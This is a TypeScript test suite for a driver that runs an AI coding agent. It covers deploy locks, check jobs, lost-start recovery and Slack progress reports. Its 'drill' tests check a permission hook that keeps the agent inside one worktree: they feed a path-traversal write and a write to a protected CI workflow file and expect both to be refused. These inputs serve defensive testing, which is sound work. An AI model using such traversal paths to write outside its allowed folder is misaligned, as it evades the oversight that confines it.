    const LOCK = '/repo/.git/auto-claude/deploy.lock'
    const first = deployMerged($, R, SPEC)
    await advance(0)
    const firstToken = h.files.get(`${LOCK}/owner`)
    expect(firstToken).toBeDefined()
    // 90 min on, the first has not ended: its lock reads as stale, and a second deploy takes it over.
    h.stale.add(LOCK)
    const second = deployMerged($, R, SPEC)
    await advance(0)
    expect(h.runs.filter(a => a.startsWith(`mv ${LOCK} ${LOCK}.stale-`))).toHaveLength(1)
    const secondToken = h.files.get(`${LOCK}/owner`)
    expect(secondToken).toBeDefined()
    expect(secondToken).not.toBe(firstToken)
    // The first finds another's job in its place, and must not remove the second's lock.
    h.release()
    await advance(2_000)
    expect(await first).toMatchObject({ kind: 'skipped', busy: true })
    expect(h.runs.filter(a => a === REMOVE)).toHaveLength(3)
    expect((await second).kind).toBe('ok')
    expect(h.runs.filter(a => a === `rm -rf ${LOCK}`)).toHaveLength(1)
    expect(h.dirs.has(LOCK)).toBe(false)
  })

  const LOCK_DIR = '/repo/.git/auto-claude/deploy.lock'
  const JOB = '/repo/worktrees/auto-deploy.job'
  const commands = (h: { runs: string[] }) => h.runs.filter(a => a === RUN).length
  // A deploy the driver before this one left: its lock, and its job if it got that far.
  function left(h: ReturnType<typeof host>['h'], owner: string, id?: string) {
    h.dirs.add(LOCK_DIR)
    h.files.set(`${LOCK_DIR}/owner`, owner)
    if (id === undefined) return
    h.files.set(`${JOB}/id`, `${id}\n`)
    h.files.set(`${JOB}/deploy.began`, '0')
    h.jobs.add(JOB)
  }
  const RJ = { ...(R as object), deployJob: { id: 'j1', at: 0, landed: 'PR #1', pid: 77 } } as never

  test('a deploy whose driver was reloaded goes on: the next one waits for its job, runs nothing again and frees the lock (1.87.0)', async () => {
    const { h, $, advance } = host()
    left(h, 'old\n100 began\nan-earlier-load\n', 'j1')
    const got = deployMerged($, RJ, SPEC)
    await advance(60_000)
    expect(h.dirs.has(LOCK_DIR)).toBe(true)
    h.jobs.delete(JOB)
    h.files.set(`${JOB}/deploy.exit`, '0\n')
    await advance(2_000)
    expect((await got).kind).toBe('ok')
    expect(commands(h)).toBe(0)
    expect(h.dirs.has(LOCK_DIR)).toBe(false)
  })

  test('the result of a deploy that ended with nobody looking is taken up, a failure as well (1.87.0)', async () => {
    const { h, $, advance } = host()
    left(h, 'old\n55 began\nanother\n', 'j1')
    h.jobs.delete(JOB)
    h.files.set(`${JOB}/deploy.exit`, '4\n')
    h.files.set(`${JOB}/deploy.err`, 'no such host\n')
    const got = deployMerged($, RJ, SPEC)
    await advance(0)
    expect(await got).toMatchObject({ kind: 'failed', why: '`bash scripts/deploy.sh` exited 4: no such host' })
    expect(commands(h)).toBe(0)
  })

  test('a lock whose process is gone is free at once, but not while its job or anything in its checkout runs (1.87.0)', async () => {
    const { h, $, advance } = host()
    left(h, 'old\n55 began\nanother\n', 'somebody-else')
    h.release()
    const got = deployMerged($, R, SPEC)
    await advance(30_000)
    expect(commands(h)).toBe(0)
    h.jobs.delete(JOB)
    h.working = true
    await advance(30_000)
    expect(commands(h)).toBe(0)
    h.working = false
    await advance(12_000)
    expect((await got).kind).toBe('ok')
    expect(commands(h)).toBe(1)
  })

  test('a lock held by a process that lives is waited for, whatever its job does (1.87.0)', async () => {
    const { h, $, advance } = host()
    h.processes.add('55')
    left(h, 'old\n55 began\nanother\n')
    const got = deployMerged($, R, SPEC)
    await advance(6 * MIN)
    expect(await got).toMatchObject({ kind: 'skipped', busy: true })
    expect(h.dirs.has(LOCK_DIR)).toBe(true)
  })

  test('a lock an earlier version left names nobody: it is free at once when nothing runs in its checkout, and not before (1.87.0)', async () => {
    const { h, $, advance } = host()
    left(h, '1798830000000-123')
    h.release()
    const got = deployMerged($, R, SPEC)
    await advance(0)
    expect(commands(h)).toBe(1)
    await advance(2_000)
    expect((await got).kind).toBe('ok')
    left(h, '1798830000000-456')
    h.working = true
    const second = deployMerged($, R, SPEC)
    await advance(30_000)
    expect(commands(h)).toBe(1)
    h.working = false
    await advance(12_000)
    expect((await second).kind).toBe('ok')
    expect(commands(h)).toBe(2)
  })

  test('a deploy that was killed is made again once, then counts as failed (1.87.0)', async () => {
    const { h, $, advance } = host()
    left(h, 'old\n100 began\nan-earlier-load\n', 'j1')
    h.jobs.delete(JOB)
    const kept: Array<{ id: string; lost?: number; pid?: number }> = []
    const got = deployMerged($, RJ, SPEC, '', async job => void kept.push(job))
    await advance(0)
    expect(commands(h)).toBe(1)
    expect(kept.at(-1)).toMatchObject({ lost: 1, pid: 77 })
    h.jobs.delete(JOB)
    await advance(2_000)
    expect(await got).toMatchObject({ kind: 'failed', why: '`bash scripts/deploy.sh` was killed before it ended, 2 times' })
    expect(commands(h)).toBe(1)
  })

  test('a deploy past its time is stopped and failed, counted from its start and not from the driver\'s (1.87.0)', async () => {
    const { h, $, advance } = host()
    await advance(8 * MIN)
    left(h, 'old\n100 began\nan-earlier-load\n', 'j1')
    const got = deployMerged($, RJ, SPEC)
    await advance(MIN)
    expect(h.jobs.has(JOB)).toBe(true)
    await advance(MIN + 2_000)
    expect(await got).toMatchObject({ kind: 'failed' })
    expect((await got as { why: string }).why).toContain('did not finish in 10 min and was stopped')
    expect(h.jobs.has(JOB)).toBe(false)
  })
})

describe('the check in a fresh checkout is a job (1.89.0)', () => {
  const JOB = '/repo/worktrees/auto-verify.job'
  const fixes = (w: W) => parseQueue(w.files.get(GOALS) ?? '').filter(i => i.condition.startsWith('The cause of')).length
  const ends = (w: W, code: number) => {
    w.files.set(`${JOB}/check.exit`, String(code))
    w.checkJobAlive = false
  }
  const ship = (w: W) => (w.store.get('auto:/repo') as { ships: Array<{ state: string; note?: string; red: number; checking?: { cuts: number } }> }).ships[0]!
  const ticks = async (w: W, n: number) => {
    for (let i = 0; i < n; i++) await w.clock.advance(TICK)
  }

  test('one that takes 25 min is watched over many ticks, started once, and the milestone lands; a reload in between changes nothing', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    w.checkJob = ['hangs']
    await planned($, w)
    await meet($, w)
    await ticks(w, 20)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await ticks(w, 30)
    expect(w.checkJobs).toBe(1)
    expect(ship(w)).toMatchObject({ state: 'ci', red: 0 })
    ends(w, 0)
    await ticks(w, 4)
    expect(ship(w).state).toBe('merged')
    expect(ship(w).checking).toBeUndefined()
    expect(w.checkJobs).toBe(1)
    expect(fixes(w)).toBe(0)
  })

  test('one cut off at 30 min or killed runs again and opens no fix; the third time the milestone is held with that reason', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    w.checkJob = ['hangs', 137, 'dies']
    await planned($, w)
    await meet($, w)
    await ticks(w, 50)
    expect(w.checkJobs).toBe(1)
    await ticks(w, 30)
    expect(w.checkJobs).toBe(3)
    const told = (part: string) => w.notifies.filter(n => n.includes(part)).length
    expect(told('was cut off at its 30 min limit; it runs again (1/3) and nothing counts against the work')).toBe(1)
    expect(told('was killed before it ended; it runs again (2/3)')).toBe(1)
    expect(told('held: add() returns a+b: its check never finished in a fresh checkout')).toBe(1)
    expect(ship(w)).toMatchObject({ state: 'held', red: 0 })
    expect(ship(w).note).toContain('it was killed before it ended, 3 times in a row; that says nothing about the work')
    expect(fixes(w)).toBe(0)
  })

  test('one that was killed once and passes the next time lands', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.checkJob = ['dies', 0]
    await planned($, w)
    await meet($, w)
    await ticks(w, 3)
    expect(ship(w).state).toBe('merged')
    expect(fixes(w)).toBe(0)
  })

  test('one that exits with an error fails as before, also after a run that was killed', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.checkJob = [143, 1]
    await planned($, w)
    await meet($, w)
    await ticks(w, 3)
    expect(ship(w)).toMatchObject({ state: 'fixing', red: 1 })
    expect(fixes(w)).toBe(1)
  })

  test('the diff judge is told that its second run did not finish, never that it failed', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    w.mergeBase = 'abc1234'
    w.nameStatus = 'M\ttests/test_a.py\n'
    w.patch = 'diff --git a/tests/test_a.py b/tests/test_a.py\n--- a/tests/test_a.py\n+++ b/tests/test_a.py\n@@ -1 +1 @@\n-x\n+y\n'
    w.checkJob = [0, 'dies', 137]
    w.headSha = 'f'.repeat(40)
    await planned($, w)
    w.verdicts.push('{"clauses": [{"clause": "the goal", "evidence": "x", "met": true}], "met": true, "reason": "x"}', '{"verdict": "ok", "reason": "fine"}')
    await $.classic.Stop(STOP)
    await w.clock.advance(1_200)
    await ticks(w, 5)
    expect(w.checkJobs).toBe(3)
    const judged = (w.files.get(LOG) ?? '').split('\n').filter(l => l.includes('"event":"diff-judge"')).map(l => JSON.parse(l) as { baseRerun?: string })
    expect(judged).toHaveLength(1)
    expect(judged[0]!.baseRerun).toBe('did not finish: it was killed before it ended, 2 times in a row, which is no result, neither a pass nor a failure')
    expect(ship(w).state).toBe('merged')
  })

  test('a run that is stopped stops its check', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.checkJob = ['hangs']
    await planned($, w)
    await meet($, w)
    await ticks(w, 4)
    expect(w.checkJobAlive).toBe(true)
    await cmd($, 'stop')
    expect(w.checkJobAlive).toBe(false)
    expect(w.files.has(`${JOB}/id`)).toBe(false)
  })

  test('two PRs are checked one after the other: the second does not take the place of the first', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await planned($, w)
    await meet($, w)
    const rec = w.store.get('auto:/repo') as { ships: object[] }
    const id = 'feat/x fresh tip-of-origin/feat/x'
    w.store.set('auto:/repo', { ...rec, ships: [...rec.ships, { goal: 'PR #9', headRef: 'feat/x', branch: 'feat/x', check: 'true', state: 'ci', pr: 9, red: 0, since: w.clock.now(), adopted: 'plan', checking: { id, cuts: 0 } }] })
    w.files.set(`${JOB}/id`, id)
    w.files.set(`${JOB}/check.began`, String(Math.floor(w.clock.now() / 1000)))
    w.checkJobAlive = true
    w.checks = '[{"bucket":"pass"}]'
    await ticks(w, 6)
    expect(w.checkJobs).toBe(0)
    expect(w.merged).toEqual([])
    ends(w, 0)
    await ticks(w, 4)
    expect(w.merged.map(m => m.split(' ')[3])).toEqual(['9', '7'])
    expect(w.checkJobs).toBe(1)
  })
})

describe('drill (integration)', () => {
  test('drill: AUTO_CLAUDE_DRILL=worktrees/g1 guards that worktree inside the session folder, with no run, loop or log', async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_DRILL = 'worktrees/g1'
    w.cwd = '/ws'
    await $.session.start({ cwd: '/ws', surface: 'terminal', isInteractive: true })
    expect((await $.tool.call({ tool: 'Write', file_path: '/ws/notes.txt', content: 'x' } as never)).deny).toContain('worktree')
    expect((await $.tool.call({ tool: 'Write', file_path: '/ws/worktrees/g1/../../notes.txt', content: 'x' } as never)).deny).toContain('worktree')
    expect((await $.tool.call({ tool: 'Write', file_path: '/ws/worktrees/g1/.github/workflows/ci.yml', content: 'x' } as never)).deny).toContain('protected path')
    expect((await $.tool.call({ tool: 'Write', file_path: '/ws/worktrees/g1/src/app.py', content: 'print(1)' } as never)).deny).toBeUndefined()
    expect([...w.files.keys()].some(k => k.startsWith('/ws/.claude/'))).toBe(false)
    expect(w.pushes).toEqual([])
  })

  test('checkPath for Bash follows the shell folder CwdChanged reports: a relative write from the main checkout is refused, from the worktree allowed', async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_DRILL = 'worktrees/g1'
    w.cwd = '/ws'
    await $.session.start({ cwd: '/ws', surface: 'terminal', isInteractive: true })
    await $.classic.CwdChanged({ hook_event_name: 'CwdChanged', old_cwd: '/elsewhere', new_cwd: '/ws', session_id: 's', transcript_path: '/tmp/s.jsonl', cwd: '/ws' } as never)
    expect((await $.tool.call({ tool: 'Bash', command: "printf 'fixed\\n' > notes.txt" } as never)).deny).toContain('worktree')
    await $.classic.CwdChanged({ hook_event_name: 'CwdChanged', old_cwd: '/ws', new_cwd: '/ws/worktrees/g1', session_id: 's', transcript_path: '/tmp/s.jsonl', cwd: '/ws/worktrees/g1' } as never)
    expect((await $.tool.call({ tool: 'Bash', command: "printf 'fixed\\n' > notes.txt" } as never)).deny).toBeUndefined()
  })

  test('drill: AUTO_CLAUDE_DRILL_LINE names the protected paths the drill may write; unset adds no refusal', async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_DRILL = 'worktrees/g1'
    w.env.AUTO_CLAUDE_DRILL_LINE = 'fix .github/workflows/ci.yml'
    w.cwd = '/ws'
    await $.session.start({ cwd: '/ws', surface: 'terminal', isInteractive: true })
    expect((await $.tool.call({ tool: 'Write', file_path: '/ws/worktrees/g1/.github/workflows/ci.yml', content: 'x' } as never)).deny).toBeUndefined()
    delete w.env.AUTO_CLAUDE_DRILL
    expect((await $.tool.call({ tool: 'Write', file_path: '/ws/notes.txt', content: 'x' } as never)).deny).toBeUndefined()
  })
})

describe('a start no end follows (1.22.1)', () => {
  const REPAIR = 'The cause of the failed deploy is found and fixed :: check: true'
  const BR3 = 'goal/03-the-cause-of-the-failed-deploy'
  const BR4 = 'goal/04-the-cause-of-the-failed-deploy'
  const line = (e: Record<string, unknown>) => `${JSON.stringify({ ts: '2026-11-29T07:16:36Z', ...e })}\n`
  type Rec = { started: number; finished: number; lost?: string[]; phase: string; logOffset: number; logLast?: string }
  const rec = (w: W) => w.store.get('auto:/repo') as Rec
  // The record and the loop as WAVE's were (2026-11-29): the log read to its end, nothing open.
  function seed(w: W, log: string, fields: Record<string, unknown>) {
    w.files.set(LOG, log)
    const lines = log.split('\n').filter(l => l !== '')
    w.store.set('auto:/repo', { ...(w.store.get('auto:/repo') as object), phase: 'run', logOffset: lines.length, logLast: lines.at(-1), logHeld: 0, ...fields })
    w.store.set('loop:/repo', { repoRoot: '/repo', seq: 4, retries: 0, wakes: 0 })
  }
  const finalRan = (w: W) => w.runs.some(r => r.includes('worktree add --detach /repo/worktrees/auto-final origin/main'))

  test('two starts, one end, both lines closed: the next tick counts the lost start finished and runs the final check', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    // Two processes started at once: one could not make its worktree and closed line 1, the
    // other started line 2 over the open milestone of the first, and only that one ended.
    w.files.set(GOALS, '- [!] add() returns a+b :: check: python3 -m unittest -q test_add <!-- blocked: could not create worktree: fatal: cannot lock ref -->\n- [!] sub() returns a-b :: check: python3 -m unittest -q test_sub <!-- deferred -->\n')
    const log = line({ event: 'start', goal: 'add() returns a+b', worktree: WT1, branch: BR1 }) + line({ event: 'start', goal: 'sub() returns a-b', worktree: WT2, branch: BR2 }) + line({ event: 'deferred', goal: 'sub() returns a-b', branch: BR2, reason: 'x' })
    seed(w, log, { started: 2, finished: 1, held: 1, worktrees: { [BR1]: WT1, [BR2]: WT2 }, ships: [] })
    expect(finalRan(w)).toBe(false)
    await w.clock.advance(TICK)
    expect(finalRan(w)).toBe(true)
    expect(w.files.get(LOG)).toContain('"event":"lost-start"')
    expect(w.notifies.some(n => n.includes(`${BR1} started but never ended`))).toBe(true)
    // The final check is a job now: the next tick reads its exit file (1.72.0).
    await w.clock.advance(TICK)
    expect(w.notifies.at(-1)).toContain('finished: the final check passed after 1 round(s)')
    expect(rec(w).lost).toEqual([BR1])
    expect(rec(w).finished).toBe(2)
  })

  test('the same branch logged as started twice is counted once, so the run goes on to the next line', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    // A second process of the session logged the same start again.
    w.files.set(LOG, `${w.files.get(LOG) ?? ''}${line({ event: 'start', goal: 'add() returns a+b', worktree: WT1, branch: BR1 })}`)
    await w.clock.advance(TICK)
    expect(rec(w).started).toBe(1)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(rec(w).finished).toBe(1)
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add ${WT2} -b ${BR2} origin/main`)
  })

  test('WAVE 2026-11-29: a repair started twice, one held PR, a deploy due: the next tick runs the final check and deploys', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.dirs = new Set()
    await planned($, w, PLAN_DEPLOY)
    // Two lines with the same text (the repair appended twice), both closed.
    w.files.set(GOALS, `- [x] add() returns a+b :: check: python3 -m unittest -q test_add\n- [x] sub() returns a-b :: check: python3 -m unittest -q test_sub\n- [!] ${REPAIR} <!-- blocked: could not create worktree -->\n- [!] ${REPAIR} <!-- deferred (access) -->\n`)
    const goal = REPAIR.split(' :: ')[0]
    const log = line({ event: 'start', goal: 'add() returns a+b', worktree: WT1, branch: BR1 }) + line({ event: 'met', goal: 'add() returns a+b', branch: BR1 })
      + line({ event: 'start', goal: 'sub() returns a-b', worktree: WT2, branch: BR2 }) + line({ event: 'met', goal: 'sub() returns a-b', branch: BR2 })
      + line({ event: 'error', goal, reason: 'fatal: cannot lock ref' })
      + line({ event: 'start', goal, worktree: '/repo/worktrees/goal-03', branch: BR3 }) + line({ event: 'start', goal, worktree: '/repo/worktrees/goal-04', branch: BR4 })
      + line({ event: 'deferred', goal, branch: BR4, reason: 'the same driver race' })
      + line({ event: 'ultracode', run: 1 })
    const ships = [
      { goal: 'add() returns a+b', headRef: BR1, branch: BR1, state: 'held', pr: 252, red: 1, since: 0, note: 'its fix goal was blocked' },
      { goal: 'sub() returns a-b', headRef: BR2, branch: BR2, state: 'merged', pr: 253, red: 0, since: 0 },
    ]
    seed(w, log, { started: 4, finished: 3, held: 2, merges: 1, worktrees: { [BR1]: WT1, [BR2]: WT2, [BR3]: '/repo/worktrees/goal-03', [BR4]: '/repo/worktrees/goal-04' }, ships, deployDue: true, deployFails: 1 })
    await w.clock.advance(TICK)
    expect(finalRan(w)).toBe(true)
    // The next tick reads the job's exit file, then deploys (1.72.0).
    await w.clock.advance(TICK)
    expect(deployRuns(w)).toEqual(['bash -lc bash scripts/deploy.sh', 'bash -lc curl -fsS http://localhost:8080/health'])
    expect(rec(w).lost).toEqual([BR3])
    expect(w.notifies.at(-1)).toContain('finished: the final check passed after 1 round(s) and what was merged is deployed')
  })

  test('an end in the log not read yet is no lost start, and an end that turns up for a lost one is not counted again', async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.files.set(GOALS, '- [x] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] sub() returns a-b :: check: python3 -m unittest -q test_sub\n')
    const read = line({ event: 'start', goal: 'add() returns a+b', worktree: WT1, branch: BR1 })
    // The met was logged after the tick read the log: the cursor is before it.
    seed(w, read, { started: 1, finished: 0, worktrees: { [BR1]: WT1 }, ships: [] })
    w.files.set(LOG, `${read}${line({ event: 'met', goal: 'add() returns a+b', branch: BR1 })}`)
    await w.clock.advance(TICK)
    expect(w.files.get(LOG)).not.toContain('"event":"lost-start"')
    expect(rec(w).finished).toBe(1)
    expect(rec(w).lost).toBeUndefined()
    // A lost start whose end shows up later (a torn read): counted finished once only.
    seed(w, line({ event: 'start', goal: 'add() returns a+b', worktree: WT1, branch: BR1 }), { started: 1, finished: 1, lost: [BR1], worktrees: { [BR1]: WT1 }, ships: [] })
    w.files.set(LOG, `${w.files.get(LOG)}${line({ event: 'blocked', goal: 'add() returns a+b', branch: BR1, reason: 'late' })}`)
    await w.clock.advance(TICK)
    expect(rec(w).finished).toBe(1)
  })
})

describe('progress while a line waits (1.23.0)', () => {
  const AFTER = 'test -f /data/m31/done'
  const ALIVE = 'tmux has-session -t m31'
  const PROG = 'tail -1 /data/m31/metrics.log'
  const HOOK = 'https://hooks.slack.com/services/T0/B0/s3cret'
  const QUEUE_PROG = `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] train M31 :: check: true :: after: ${AFTER} :: alive: ${ALIVE} :: progress: ${PROG} :: every: 10m\n`
  // Reports every 10 min stand in for hourly ones, so hours of training simulate quickly.
  const U = 10 * MIN
  const PROGRESS_LOG = '/repo/.claude/auto-progress.md'
  const reports = (w: W) => w.notifies.filter(n => n.includes('progress: train M31'))
  const asked = (w: W, why: string) => w.prompts.filter(p => p.includes(`A wait looks ${why}`))

  // A run whose first line is built and shipped, so only the training waits.
  async function waiting($: Engine, w: W, start = 'start') {
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    w.cmdExit.set(PROG, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, start)
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE_PROG)
    expect(String((await ready($)).result)).toContain('Plan accepted')
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(TICK)
  }

  test('a training is reported when its wait starts and every `every`, with no model turn, to Slack and .claude/auto-progress.md; the URL is never shown (ArtifactNet 2026-11-30)', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_SLACK_WEBHOOK = HOOK
    w.env.AUTO_CLAUDE_SLACK_LEVEL = 'all'
    await waiting($, w)
    for (let h = 1; h <= 7; h++) {
      w.cmdOut.set(PROG, `warming\nep ${h * 5}/40 loss ${(1 / h).toFixed(3)}\n\n`)
      // One report per step: every 10 min, on the 3 min poll after it.
      await w.clock.advance(U + 2 * MIN)
    }
    const r = reports(w)
    expect(r.length).toBeGreaterThanOrEqual(7)
    expect(r.length).toBeLessThanOrEqual(9)
    expect(r.at(-1)).toContain('ep 35/40 loss 0.143')
    expect(r.at(-1)).toMatch(/waited 1\.\d h/)
    // Reported by the driver: the model was never woken for it.
    expect(w.prompts.some(p => p.includes('A wait looks stalled') || p.includes('A wait looks anomalous'))).toBe(false)
    expect(w.slack.filter(t => t.includes('progress: train M31'))).toHaveLength(r.length)
    expect(w.files.get(PROGRESS_LOG)).toContain('ep 35/40 loss 0.143')
    expect(w.files.get(PROGRESS_LOG)?.split('\n').filter(l => l.startsWith('- ')).length).toBe(r.length)
    expect(w.files.get('/repo/.git/info/exclude')).toContain('.claude/auto-progress.md')
    expect((await cmd($, 'status')).text).toContain('ep 35/40 loss 0.143')
    expect(w.files.get(PIECE)).toMatch(/^auto·wait 1h\d+m, ep 35\/40 loss 0\.143·R1/)
    expect([...w.notifies, ...w.slack, w.files.get(LOG) ?? '', w.files.get(PROGRESS_LOG) ?? ''].join('\n')).not.toContain('s3cret')
  })

  test('without a webhook the reports stay in the session; a Slack that refuses is told once by a toast and the run goes on', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await waiting($, w)
    await w.clock.advance(2 * U)
    expect(reports(w).length).toBeGreaterThanOrEqual(2)
    expect(w.slack).toEqual([])
    w.env.AUTO_CLAUDE_SLACK_WEBHOOK = HOOK
    w.env.AUTO_CLAUDE_SLACK_LEVEL = 'all'
    w.slackDown = true
    await w.clock.advance(2 * U)
    expect(reports(w).length).toBeGreaterThanOrEqual(4)
    expect(w.slack).toEqual([])
    expect(w.notifies.join('\n')).not.toContain('s3cret')
    w.slackDown = false
    await w.clock.advance(U + MIN)
    expect(w.slack.some(t => t.includes('progress: train M31'))).toBe(true)
  })

  test('the same progress twice in a row asks the model once (alive but stuck); moving again clears it, and a new stall is asked again', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await waiting($, w)
    w.cmdOut.set(PROG, 'ep 3/40')
    await w.clock.advance(3 * U + 5 * MIN)
    expect(asked(w, 'stalled')).toHaveLength(1)
    expect(asked(w, 'stalled')[0]).toContain('may be alive but stuck')
    expect(asked(w, 'stalled')[0]).toContain('ep 3/40')
    expect(w.notifies.some(n => n.includes('a waited-on job stopped moving'))).toBe(true)
    expect(reports(w).some(n => n.includes('[unchanged 2x]'))).toBe(true)
    expect(w.files.get(PIECE)).toMatch(/^!auto·wait [\dhm]+, progress stalled/)
    await w.clock.advance(2 * U)
    expect(asked(w, 'stalled')).toHaveLength(1)
    w.cmdOut.set(PROG, 'ep 4/40')
    await w.clock.advance(U + MIN)
    expect(w.files.get(PIECE)).toMatch(/^auto·wait [\dhm]+, ep 4\/40/)
    await w.clock.advance(3 * (U + MIN))
    expect(asked(w, 'stalled')).toHaveLength(2)
  })

  test('a failing progress command is reported as failed and, repeated, read as a stall', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await waiting($, w)
    w.cmdExit.set(PROG, 1)
    w.cmdOut.set(PROG, 'tail: /data/m31/metrics.log: No such file or directory')
    await w.clock.advance(2 * U + 5 * MIN)
    expect(reports(w).some(n => n.includes('progress failed (exit 1): tail: /data/m31/metrics.log'))).toBe(true)
    expect(asked(w, 'stalled')).toHaveLength(1)
    expect(asked(w, 'stalled')[0]).toContain('failed')
  })

  test('exit 2 from progress asks the model at once, once per distinct output, and flags the report', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_SLACK_WEBHOOK = HOOK
    w.env.AUTO_CLAUDE_SLACK_LEVEL = 'attention'
    await waiting($, w)
    w.cmdOut.set(PROG, 'ep 7 loss nan')
    w.cmdExit.set(PROG, 2)
    await w.clock.advance(U + MIN)
    expect(asked(w, 'anomalous')).toHaveLength(1)
    expect(asked(w, 'anomalous')[0]).toContain('ep 7 loss nan')
    expect(asked(w, 'anomalous')[0]).toContain('stopped and relaunched')
    expect(w.slack.some(t => t.includes('! progress: train M31') && t.includes('[look]'))).toBe(true)
    await w.clock.advance(U + MIN)
    expect(asked(w, 'anomalous')).toHaveLength(1)
    w.cmdOut.set(PROG, 'ep 9 val diverged')
    await w.clock.advance(U + MIN)
    expect(asked(w, 'anomalous')).toHaveLength(2)
  })

  test('waiting on a job whose progress moves is left out of maxWaitHours', { options: { maxHours: 0.3, maxWaitHours: 0.5 }, timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await waiting($, w)
    for (let h = 1; h <= 8; h++) {
      w.cmdOut.set(PROG, `ep ${h}`)
      await w.clock.advance(U)
    }
    expect(w.notifies.some(n => n.includes('time cap'))).toBe(false)
    expect((await cmd($, 'status')).text).toContain('auto-claude on')
  })

  test('a stalled job counts toward maxWaitHours as before', { options: { maxHours: 0.3, maxWaitHours: 0.5 }, timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await waiting($, w)
    w.cmdOut.set(PROG, 'ep 1')
    for (let h = 1; h <= 8; h++) await w.clock.advance(U)
    expect(w.notifies.some(n => n.includes('time cap'))).toBe(true)
  })

  test('wait_until takes progress and every, refuses a bad every, every without progress and a progress on a milestone worktree; the line keeps them', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const UNTIL = 'test -f /data/m22/final.json'
    await planned($, w)
    const call = (input: Record<string, string>) => $.tool.call({ tool: 'mcp__auto-claude__wait_until', ...input } as never)
    w.cmdExit.set(UNTIL, 1)
    expect((await call({ until: UNTIL, reason: 'x', progress: 'tail -1 /data/m22/log', every: 'often' })).deny).toContain('every must be a duration')
    expect((await call({ until: UNTIL, reason: 'x', every: '1h' })).deny).toContain('give progress too')
    expect((await call({ until: UNTIL, reason: 'x', progress: `tail -1 ${WT1}/train.log` })).deny).toContain('will not be there when this is polled')
    expect(String((await call({ until: UNTIL, reason: 'x' })).result)).toContain('No progress was given')
    expect(String((await call({ until: UNTIL, reason: 'M22 training', progress: 'tail -1 /data/m22/log', every: '30m' })).result)).toContain('every 30m')
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(parseQueue(w.files.get(GOALS) ?? '')[0]).toMatchObject({ condition: 'add() returns a+b', after: UNTIL, progress: 'tail -1 /data/m22/log', everyMs: 30 * MIN, base: BR1 })
  })
})

describe('Slack decisions on a wait (1.24.0)', () => {
  const AFTER = 'test -f /data/m31/done'
  const ALIVE = 'tmux has-session -t m31'
  const HOOK = 'https://hooks.slack.com/services/T0/B0/s3cret'
  const QUEUE_LATE = `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] train M31 :: check: true :: after: ${AFTER} :: alive: ${ALIVE} :: within: 90m\n`
  const U = 10 * MIN
  const asked = (w: W) => w.prompts.filter(p => p.includes('A wait looks late'))
  const offers = (w: W) => w.slackBodies.filter(b => (b.blocks ?? []).some(x => x.type === 'actions'))
  const valueOf = (w: W) => String(offers(w).at(-1)!.blocks!.find(x => x.type === 'actions').elements[0].value)
  const tokenOf = (w: W) => valueOf(w).split('.')[0]!
  const decided = (w: W) => (w.files.get(LOG) ?? '').split('\n').filter(l => l.trim() !== '').map(l => JSON.parse(l) as Record<string, unknown>).filter(e => e.event === 'wait-decided')

  // A run whose training waits, with Slack and the Worker set up, past its within.
  async function offered($: Engine, w: W, slackOn = true) {
    w.env.AUTO_CLAUDE_SLACK_WEBHOOK = HOOK
    w.files.set('/home/.claude/linear-agent.json', JSON.stringify({ url: 'https://agent.test', token: 'tok-x' }))
    w.agent.slack = slackOn
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE_LATE)
    expect(String((await ready($)).result)).toContain('Plan accepted')
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(TICK)
    await w.clock.advance(85 * MIN)
    await w.clock.advance(U)
  }

  test('an ask goes to Slack as three buttons, not to the model; one Slack message, the token in each button, status says so', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await offered($, w)
    expect(asked(w)).toHaveLength(0)
    expect(offers(w)).toHaveLength(1)
    const actions = offers(w)[0]!.blocks!.find(x => x.type === 'actions')
    expect(actions.elements.map((e: any) => e.action_id)).toEqual(['auto-claude:wait:keep', 'auto-claude:wait:model', 'auto-claude:wait:hold'])
    expect(new Set(actions.elements.map((e: any) => e.value)).size).toBe(1)
